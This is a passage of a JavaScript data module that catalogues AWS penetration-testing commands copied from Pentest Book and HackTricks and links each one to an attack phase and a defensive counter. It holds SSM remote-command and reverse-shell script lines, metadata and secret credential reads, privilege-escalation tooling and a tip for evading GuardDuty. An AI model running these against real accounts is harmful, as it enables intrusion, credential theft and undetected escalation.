      cmd('cloudfrunt','# https://github.com/MindPointGroup/cloudfrunt\ngit clone --recursive https://github.com/MindPointGroup/cloudfrunt\npip install -r requirements.txt\npython cloudfrunt.py -o cloudfrunt.com.s3-website-us-east-1.amazonaws.com -i S3-cloudfrunt -l list.txt'),
    ]),
  ],
  systemsmanager:[
    group('Run Command',[
      cmd('Managed instances','aws ssm describe-instance-information\naws ssm describe-instance-information --output text --query "InstanceInformationList[*]"'),
      cmd('Run a command, then read its output',`aws ssm send-command --instance-ids "INSTANCE-ID-HERE" --document-name "AWS-RunShellScript" --comment "IP config" --parameters commands=ifconfig --output text --query "Command.CommandId"
aws ssm list-command-invocations --command-id "COMMAND-ID-HERE" --details --query "CommandInvocations[].CommandPlugins[].{Status:Status,Output:Output}"`),
      cmd('Target by instance ID tag',`aws ssm send-command --document-name "AWS-RunShellScript" --comment "RCE test: whoami" --targets "Key=instanceids,Values=[instanceid]" --parameters 'commands=whoami'
aws ssm list-command-invocations --command-id "[CommandId]" --details`),
      cmd('Run a script stored in S3 (reverse.sh: bash -i >& /dev/tcp/REVERSE-SHELL-CATCHER/9999 0>&1)',`aws ssm send-command --document-name "AWS-RunRemoteScript" --instance-ids "INSTANCE-ID-HERE" --parameters '{"sourceType":["S3"],"sourceInfo":["{\\"path\\":\\"PATH-TO-S3-SHELL-SCRIPT\\"}"],"commandLine":["/bin/bash NAME-OF-SHELL-SCRIPT"]}' --query "Command.CommandId"`),
    ]),
    group('Parameter Store',[
      cmd('List and read parameters','aws ssm describe-parameters\naws ssm get-parameters --name <NameYouFindAbove>'),
    ]),
  ],
  secretsmanager:[
    group('Secrets',[cmd('Read a secret with container credentials','aws secretsmanager get-secret-value --secret-id <value> --profile <container tokens>')]),
  ],
  sns:[
    group('Topics',[cmd('Publish to a topic','aws sns publish --topic-arn arn:aws:sns:us-east-1:*account id*:aaa --message aaa')]),
  ],
  vpc:[
    group('Direct Connect',[cmd('List Direct Connect connections','aws directconnect describe-connections')]),
  ],
  cognito:[
    group('Identity-pool credentials',[cmd('Requests to look for','# Check for cognito-identity requests with GetCredentialsForIdentity')]),
  ],
};

export const pentestBookAccountWide=[
  group('Find AWS in a domain or company',[
    cmd('Subdomains',`./sub.sh -s example.com
assetfinder example.com
python3 dnsrecon.py -d example.com -D subdomains-top1mil-5000.txt -t brt`),
    cmd('Reverse DNS lookups','host subdomain.domain.com\nhost IP'),
    cmd('Bucket finders','python3 cloud_enum.py -k example.com\nruby lazys3.rb companyname\n# https://github.com/bbb31/slurp\nslurp domain -t example.com'),
  ]),
  group('All-in-one AWS tools',[
    cmd('WeirdAAL','# https://github.com/carnal0wnage/weirdAAL\npip3 install -r requirements\ncp env.sample .env\nvim .env\npython3 weirdAAL.py -l'),
    cmd('Pacu','# https://github.com/RhinoSecurityLabs/pacu\nbash install.sh\npython3 pacu.py\nimport_keys --all\nls'),
    cmd('Others',`# https://github.com/dagrz/aws_pwn
# https://github.com/BishopFox/smogcloud
smogcloud
# https://github.com/elitest/Redboto
# https://github.com/lyft/cartography
# https://github.com/grines/scour`),
  ]),
  group('Remove everything in your own account',[
    cmd('aws-nuke (fill nuke-config.yml from aws sts get-caller-identity)',`# https://github.com/rebuy-de/aws-nuke
./aws-nuke -c nuke-config.yml
aws iam create-account-alias --account-alias unique-name
./aws-nuke -c nuke-config.yml --no-dry-run`),
    cmd('cloud-nuke','# https://github.com/gruntwork-io/cloud-nuke\ncloud-nuke aws'),
  ]),
];

// Copied from HackTricks Cloud's AWS Pentesting page at hacktricksMethodologyCommit.
// Labels are HackTricks' comments; TRACE grouped them by service.
export const hacktricksServiceCommands={
  sts:[
    group('Whoami',[
      cmd('Easiest way, but might be monitored?','aws sts get-caller-identity\naws iam get-user # This will get your own user'),
      cmd('If you have a Key ID (maps the key to its account, but does not say whether the key is active)','aws sts get-access-key-info --access-key-id=ASIA1234567890123456'),
      cmd('Get inside error message (only with explicit authorization and a controlled topic: a valid Publish can deliver a message)','aws sns publish --topic-arn arn:aws:sns:us-east-1:*account id*:aaa --message aaa'),
      cmd('From metadata','TOKEN=`curl -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"`\ncurl -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/dynamic/instance-identity/document'),
    ]),
  ],
  iam:[
    group('Credentials on disk',[
      cmd('Local file read targets','/home/USERNAME/.aws/credentials\nC:\\Users\\USERNAME\\.aws\\credentials'),
    ]),
    group('Privilege-escalation analysis',[
      cmd('Pacu: permissions and privileged permissions',`pip3 install pacu
pacu
> import_keys <profile_name> # import 1 profile from .aws/credentials
> import_keys --all # import all profiles
> list # list modules
> exec iam__enum_permissions # Get permissions
> exec iam__privesc_scan # List privileged permissions`),
      cmd('PMapper: graph users and roles, then query escalation paths',`pip install principalmapper
pmapper --profile dev graph create
pmapper --profile dev graph display # Show basic info
pmapper --profile dev visualize # Generate svg graph file (can also be png, dot and graphml)
pmapper --profile dev visualize --only-privesc # Only privesc permissions
pmapper --profile dev analysis
pmapper --profile dev query 'who can do iam:CreateUser'
pmapper --profile dev query 'preset privesc *' # Get privescs with admins
pmapper --profile dev orgs create
pmapper --profile dev orgs display`),
      cmd('Cloudsplaining: least-privilege violations report',`pip install cloudsplaining
cloudsplaining download --profile dev
cloudsplaining scan --input-file /private/tmp/cloudsplaining/dev.json --output /tmp/files/`),
      cmd('AWSHound: BloodHound OpenGraph of candidate attack paths (validate every unresolved condition)',`go build -o awshound ./cmd/awshound
./awshound all --profile dev -o graph.json
./awshound all --profile dev,staging --regions us-east-1,us-west-2 -o graph.json
./awshound all --profile management \\
  --org-role OrganizationAccountAccessRole -o graph.json
./awshound all --input-dir raw/ -o graph.json`),
    ]),
  ],
  organizations:[
    group('Management account to member accounts',[
      cmd('Child account IDs (paginated: follow NextToken until every account is returned)','aws organizations list-accounts'),
    ]),
  ],
  cloudfront:[
    group('Subdomain-hijacking conditions',[
      cmd('cloudjack: Route 53 and CloudFront configurations left by deleted distributions or CNAMEs','# https://github.com/prevade/cloudjack'),
    ]),
  ],
  route53:[
    group('Subdomain-hijacking conditions',[
      cmd('cloudjack: Route 53 and CloudFront configurations left by deleted distributions or CNAMEs','# https://github.com/prevade/cloudjack'),
    ]),
  ],
};

// HackTricks' methodology, condensed. Step text is HackTricks'; the services
// are where TRACE keeps that step's commands and counters.
export const hacktricksMethodologySteps=[
  {title:'Obtain credentials',text:'Leaks in GitHub (OSINT), social engineering, password reuse, SSRF to the metadata endpoint, a local file read of .aws/credentials, breached third parties, an internal employee, or Cognito credentials. Or compromise an unauthenticated service that is exposed.',services:['ec2','iam','cognito']},
  {title:'Identify them',text:'After obtaining credentials, determine who they belong to and what they can access before performing basic enumeration.',services:['sts']},
  {title:'Enumerate',text:'Organization, then the privileges of each IAM entity, then the services in use. Without IAM read access, test which actions are allowed.',services:['organizations','iam']},
  {title:'Escalate',text:'If you can check your permissions over different resources, look for paths that grant additional access.',services:['iam']},
  {title:'Check what is exposed',text:'VM or container ports, databases, queues, snapshots, or buckets exposed to the Internet may provide further access into the account.',services:['ec2','rds','sqs','s3']},
  {title:'Compromise the organization',text:'From the management account, the OrganizationAccountAccessRole created in member accounts grants administrator access unless a custom role name was chosen.',services:['organizations']},
];

export const hacktricksDetectionNote='The AWS CLI sends the operating system and version in its User-Agent. CloudTrail records it, and GuardDuty raises PenTest:IAMUser/KaliLinux, ParrotLinux, and PentooLinux findings for those distributions. HackTricks notes that overriding the User-Agent defeats those findings.';

const tool=(name,url,note,code='')=>({name,url,note,code});
export const hacktricksTools=[
  {title:'Recon',tools:[
    tool('aws-recon','https://github.com/darkbitio/aws-recon','Multi-threaded collection of resource attributes and security metadata.',`gem install aws_recon
AWS_PROFILE=<profile> aws_recon \\
  --services S3,EC2 \\
  --regions global,us-east-1,us-east-2 \\
  --verbose`),
    tool('cloudlist','https://github.com/projectdiscovery/cloudlist','Multi-cloud listing of hostnames and IP addresses.'),
    tool('cloudmapper','https://github.com/duo-labs/cloudmapper','Collection, reports, public and unused resources, IAM, and audit.',`python3 cloudmapper.py collect --accounts dev
python3 cloudmapper.py stats --accounts dev
python3 cloudmapper.py report --accounts dev
python3 cloudmapper.py audit --accounts dev --json > audit.json
python3 cloudmapper.py audit --accounts dev --markdown > audit.md
python3 cloudmapper.py iam_report --accounts dev
python3 cloudmapper.py find_admins --accounts dev
python3 cloudmapper.py find_unused --accounts dev
python3 cloudmapper.py public --accounts dev
python cloudmapper.py prepare --account dev
python cloudmapper.py webserver #Show webserver`),
    tool('cartography','https://github.com/lyft/cartography','Assets and relationships in a Neo4j graph.',`pip install cartography
docker run -d --publish=7474:7474 --publish=7687:7687 \\
  --volume=cartography-neo4j:/data --env=NEO4J_AUTH=none neo4j:5-community
AWS_PROFILE=dev AWS_DEFAULT_REGION=us-east-1 \\
  cartography --neo4j-uri bolt://127.0.0.1:7687 --selected-modules aws`),
    tool('starbase','https://github.com/JupiterOne/starbase','Graph of cloud, SaaS, and security-control assets.'),
    tool('aws-inventory','https://github.com/nccgroup/aws-inventory','Legacy Python 2.7 discovery through list/describe APIs.'),
    tool('aws_public_ips','https://github.com/arkadiyt/aws_public_ips','Public IPv4 and IPv6 addresses in an account.'),
  ]},
  {title:'Privesc & exploiting',tools:[
    tool('SkyArk','https://github.com/cyberark/SkyArk','AWStealth finds privileged entities, including shadow admins.'),
    tool('Pacu','https://github.com/RhinoSecurityLabs/pacu','Exploitation framework; commands are on the IAM page.'),
    tool('PMapper','https://github.com/nccgroup/PMapper','IAM as a graph of escalation paths; commands are on the IAM page.'),
    tool('AWSHound','https://github.com/AWSHound/AWSHound','BloodHound OpenGraph of candidate paths; commands are on the IAM page.'),
    tool('cloudsplaining','https://github.com/salesforce/cloudsplaining','Risk-prioritized least-privilege report.'),
    tool('cloudjack','https://github.com/prevade/cloudjack','Route 53 and CloudFront hijacking conditions.'),
    tool('ccat','https://github.com/RhinoSecurityLabs/ccat','ECR pull, modify, and push; authorized repositories only.'),
    tool('Dufflebag','https://github.com/bishopfox/dufflebag','Searches exposed EBS snapshots for secrets.'),
  ]},
  {title:'Audit',tools:[
    tool('cloudsploit','https://github.com/aquasecurity/cloudsploit','Configuration-risk scanner.',`./index.js --csv=file.csv --console=table --config ./config.js
# Compiance options: --compliance {hipaa,cis,cis1,cis2,pci}
## use "cis" for cis level 1 and 2`),
    tool('Prowler','https://github.com/prowler-cloud/prowler','Security and compliance checks.',`pip install prowler
prowler -v
prowler <provider>
prowler aws --profile custom-profile [-M csv json json-asff html]`),
    tool('CloudFox','https://github.com/BishopFox/cloudfox','Situational awareness and exploitable paths.','cloudfox aws --profile [profile-name] all-checks'),
    tool('ScoutSuite','https://github.com/nccgroup/ScoutSuite','Point-in-time multi-cloud audit.',`virtualenv -p python3 venv
source venv/bin/activate
pip install scoutsuite
scout --help
scout aws -p dev`),
    tool('cs-suite','https://github.com/SecurityFTW/cs-suite','Legacy, Python 2.7; isolate it.'),
    tool('Zeus','https://github.com/DenizParlak/Zeus','Legacy Bash audit; check against current AWS guidance.'),
  ]},
  {title:'Constant audit',tools:[
    tool('cloud-custodian','https://github.com/cloud-custodian/cloud-custodian','YAML policies that query, filter, and act on resources.'),
    tool('pacbot','https://github.com/tmobile/pacbot','Continuous compliance monitoring and auto-fix.'),
    tool('streamalert','https://github.com/airbnb/streamalert','Serverless real-time log rules and alerts.'),
  ]},
];

export const hacktricksLabs=[
  tool('CloudGoat','https://github.com/RhinoSecurityLabs/cloudgoat','Disposable accounts only.'),
  tool('IAM Vulnerable','https://github.com/BishopFox/iam-vulnerable','IAM privilege-escalation playground.'),
  tool('SadCloud','https://github.com/nccgroup/sadcloud','Deliberately insecure infrastructure.'),
  tool('TerraGoat','https://github.com/bridgecrewio/terragoat','Vulnerable-by-design Terraform.'),
  tool('AWSGoat','https://github.com/ine-labs/AWSGoat','Multiple escalation paths.'),
  tool('flaws.cloud','http://flaws.cloud/',''),
  tool('flaws2.cloud','http://flaws2.cloud/',''),
  tool('Stratus Red Team','https://github.com/Datadog/stratus-red-team/','Granular adversary emulation.'),
  tool('AWS Threat Simulation and Detection','https://github.com/sbasu7241/AWS-Threat-Simulation-and-Detection/tree/main','Stratus scenarios with detection analysis.'),
];

export const hacktricksDebug=group('Capture AWS CLI requests in a proxy',[
  cmd('Proxy, trust the proxy CA, and run the CLI normally (--no-verify-ssl only for controlled debugging)',`export HTTP_PROXY=http://localhost:8080
export HTTPS_PROXY=http://localhost:8080
aws --no-verify-ssl ...
curl http://127.0.0.1:8080/cert --output Downloads/certificate.cer
openssl x509 -inform der -in Downloads/certificate.cer -out Downloads/certificate.pem
export AWS_CA_BUNDLE=~/Downloads/certificate.pem
aws ...`),
]);

const section=(anchor,heading,focus)=>({
  anchor,heading,focus,
  url:`${pentestBook.url}#${anchor}`,
  reviewedSource:`${pentestBook.reviewedSource}#${anchor}`,
});

// Headings verified in enumeration/cloud/aws.md at pentestBookCommit.
// Focus lines are TRACE summaries, not quotations.
export const pentestBookAnchors=['instance-metadata-service-imds','ssrf-bypass-techniques','aws-basic-info','s3','iam','ebs','ec2','cloudfront','aws-lambda','aws-rds','ecr','ecs','aws-cognito-api','aws-systems-manager'];

export const pentestBookSections={
  iam:[section('iam','IAM','Credential profiles, key-ID prefixes, policy enumeration loops, and IAM enumeration and privilege-escalation tools.')],
  sts:[section('iam','IAM (STS calls)','The IAM section also covers caller identity, account lookup from an access key, session tokens, and the ASIA prefix for temporary keys.')],
  ec2:[
    section('instance-metadata-service-imds','Instance Metadata Service (IMDS)','IMDSv1 and IMDSv2 request flow, the instance-role credential path, and how to check which version an instance enforces.'),
    section('ec2','EC2','Instance, snapshot, and security-group enumeration, plus user-data and AMI abuse examples.'),
    section('ebs','EBS','Locating public snapshots and mounting one from a volume to inspect its contents.'),
  ],
  ecs:[
    section('ssrf-bypass-techniques','SSRF Bypass Techniques','Includes the ECS/Fargate container-credentials endpoint alongside encoded metadata addresses.'),
    section('ecs','ECS','Short service description only.'),
  ],
  fargate:[section('ssrf-bypass-techniques','SSRF Bypass Techniques','The container-credentials endpoint listed for ECS also applies to Fargate tasks.')],
  eks:[section('aws-basic-info','AWS basic info','Contains a cluster listing, kubeconfig update, and Kubernetes secret read sequence.')],
  s3:[section('s3','S3','Bucket discovery tools, permission checks, takeover of deleted bucket names, and writable-bucket script injection.')],
  rds:[section('aws-rds','AWS RDS','Restoring a public snapshot into an attacker-controlled instance and resetting its master password.')],
  lambda:[section('aws-lambda','AWS Lambda','Function code download, command injection through API endpoints, and credential reads from process environment.')],
  cloudfront:[section('cloudfront','Cloudfront','Alternate-domain (CNAME) hijacking when a pointed hostname is missing from the distribution.')],
  ecr:[section('ecr','ECR','Registry login, image listing, and layer download.')],
  cognito:[section('aws-cognito-api','AWS Cognito API','Watching for GetCredentialsForIdentity calls that hand out temporary AWS credentials.')],
  systemsmanager:[section('aws-systems-manager','AWS Systems Manager','Run Command execution, remote-script shells, and Parameter Store reads.')],
};

// ---------------------------------------------------------------------------
// TRACE's editorial layer. Nothing below is copied: it places each copied group
// in an attack phase and links it to the AWS-sourced counters in field-counters.js.
export const fieldPhases=[
  {id:'outside',label:'From outside'},
  {id:'identify',label:'Identify the credentials'},
  {id:'enumerate',label:'Enumerate'},
  {id:'access',label:'Reach credentials and data'},
  {id:'escalate',label:'Escalate, execute, persist'},
  {id:'tools',label:'Tools and audit checks'},
];

export const fieldSources={
  rayrt:{short:'RayRT',...rayrt},
  pentestBook:{short:'Pentest Book',...pentestBook},
  hacktricks:{short:'HackTricks',...hacktricksMethodology},
};
const sourceCommands={rayrt:rayrtServiceCommands,pentestBook:pentestBookServiceCommands,hacktricks:hacktricksServiceCommands};

// [phase, ...counter ids] for every copied group, keyed by source, service, and group title.
export const fieldClassification={
  rayrt:{
    iam:{'Identities and policies':['enumerate'],'One user in depth':['enumerate'],'Group, customer-managed, and role policies':['enumerate'],'Cross-account ("unauthenticated") principal check':['outside'],'Persistence: new user with console password':['escalate','iam-credential-report'],'Pacu':['tools','iam-validate-policy'],'Leaked keys (code-search dorks)':['outside','iam-credential-report'],'ScoutSuite findings listed for IAM':['tools']},
    sts:{'Caller identity':['identify','guardduty-iam']},
    s3:{'Buckets and objects':['access','s3-data-events'],'Public access, policies, and ACLs':['enumerate','s3-bpa'],'Search-engine dorks':['outside','s3-bpa'],'ScoutSuite findings listed for S3':['tools']},
    ec2:{'Instances':['enumerate','ec2-userdata'],'Instance metadata':['access','ec2-imdsv2','guardduty-iam','sts-revoke'],'ScoutSuite findings listed for EC2':['tools']},
    vpc:{'Network inventory':['enumerate']},
    lambda:{'Layers':['enumerate'],'Functions and events':['enumerate','lambda-env']},
    dynamodb:{'Tables and items':['access']},
    rds:{'Instances and leaked credentials':['enumerate']},
    secretsmanager:{'Secrets':['access','secrets-cloudtrail']},
  },
  pentestBook:{
    ec2:{'Instance metadata (IMDSv1 and IMDSv2)':['access','ec2-imdsv2','guardduty-iam','sts-revoke'],'Instances, snapshots, and security groups':['enumerate'],'Access and execution paths':['escalate','ec2-userdata'],'Public EBS snapshots':['outside','ebs-snapshot-bpa'],'Tools':['tools']},
    ecs:{'Container credentials endpoint':['access','ecs-task-role','sts-revoke']},
    fargate:{'Container credentials endpoint':['access','ecs-task-role','sts-revoke']},
    eks:{'Cluster access':['access','eks-access-entries']},
    s3:{'Basic commands':['access','s3-data-events'],'Find buckets':['outside','s3-bpa'],'Check bucket permissions and files':['outside','s3-bpa'],'Bucket pillaging with Pacu':['access','s3-data-events']},
    iam:{'Credentials and profiles':['identify','iam-credential-report'],'Users, keys, and policies':['enumerate'],'Escalation paths':['escalate','iam-validate-policy'],'Key-ID prefixes':['identify'],'Tools':['tools']},
    sts:{'Identity and session calls':['identify','guardduty-iam'],'Key-ID prefixes':['identify']},
    lambda:{'Functions':['enumerate','lambda-env'],'Attacks':['access','lambda-env']},
    apigateway:{'Stages':['enumerate']},
    rds:{'Instances':['enumerate'],'Restore a public snapshot':['outside','rds-public-snapshot']},
    ecr:{'Images and layers':['access']},
    cloudfront:{'Alternate-domain hijack check':['outside','cloudfront-cert']},
    systemsmanager:{'Run Command':['escalate','ssm-tag-scope'],'Parameter Store':['access']},
    secretsmanager:{'Secrets':['access','secrets-cloudtrail']},
    sns:{'Topics':['enumerate']},
    vpc:{'Direct Connect':['enumerate']},
    cognito:{'Identity-pool credentials':['access','cognito-guest']},
  },
  hacktricks:{
    sts:{'Whoami':['identify','guardduty-iam']},
    iam:{'Credentials on disk':['access','iam-credential-report'],'Privilege-escalation analysis':['escalate','iam-validate-policy']},
    organizations:{'Management account to member accounts':['escalate','org-access-role']},
    cloudfront:{'Subdomain-hijacking conditions':['outside','cloudfront-cert']},
    route53:{'Subdomain-hijacking conditions':['outside']},
  },
};

const phaseOrder=Object.fromEntries(fieldPhases.map((phase,index)=>[phase.id,index]));
const sourceOrder={rayrt:0,pentestBook:1,hacktricks:2};
// Every copied group for a service, tagged with its source, phase, and counters.
export const fieldGroupsForService=id=>Object.entries(sourceCommands).flatMap(([source,mapping])=>(mapping[id]||[]).map(item=>{
  const [phase,...counters]=fieldClassification[source]?.[id]?.[item.title]||[];
  return {...item,source,service:id,phase,counters};
})).sort((a,b)=>phaseOrder[a.phase]-phaseOrder[b.phase]||sourceOrder[a.source]-sourceOrder[b.source]);

export const cheatsheetsForService=id=>({groups:fieldGroupsForService(id),sections:pentestBookSections[id]||[]});
export const cheatsheetCommandCount=groups=>groups.reduce((total,item)=>total+item.commands.length,0);
export const cheatsheetSearchText=id=>{
  const {groups,sections}=cheatsheetsForService(id);
  return [...groups.flatMap(item=>[item.title,...item.commands.flatMap(entry=>[entry.label,entry.code])]),...sections.flatMap(item=>[item.heading,item.focus])].join(' ');
};
